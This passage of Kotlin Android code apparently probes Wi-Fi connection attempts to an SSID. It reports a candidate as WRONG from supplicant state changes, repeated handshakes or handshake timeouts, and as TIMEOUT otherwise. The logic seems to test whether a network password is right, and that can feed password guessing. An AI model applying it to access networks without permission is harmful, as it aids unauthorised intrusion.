            if (handshakeStart != 0L && (st == SupplicantState.DISCONNECTED ||
                    st == SupplicantState.INACTIVE || st == SupplicantState.SCANNING ||
                    st == SupplicantState.DORMANT)
            ) {
                dbg.appendLine("    await '$ssid' handshake→$st → WRONG last=[$last]")
                return Probe.WRONG
            }
            prevState = st
            if (handshakeCount > MAX_HANDSHAKE) {
                dbg.appendLine("    await '$ssid' handshake x$handshakeCount → WRONG last=[$last]")
                return Probe.WRONG
            }
            if (handshakeStart != 0L && SystemClock.elapsedRealtime() - handshakeStart > HANDSHAKE_GRACE_MS) {
                dbg.appendLine("    await '$ssid' handshake>${HANDSHAKE_GRACE_MS}ms → WRONG last=[$last]")
                return Probe.WRONG
            }
            Thread.sleep(250)
        }
        // Hết giờ mà chưa từng vào bắt tay (không với tới AP / tín hiệu yếu) → không kết luận chắc.
        dbg.appendLine("    await '$ssid' TIMEOUT handshake=${handshakeStart != 0L} want netId=$netId last=[$last]")
        return Probe.TIMEOUT
    }
}
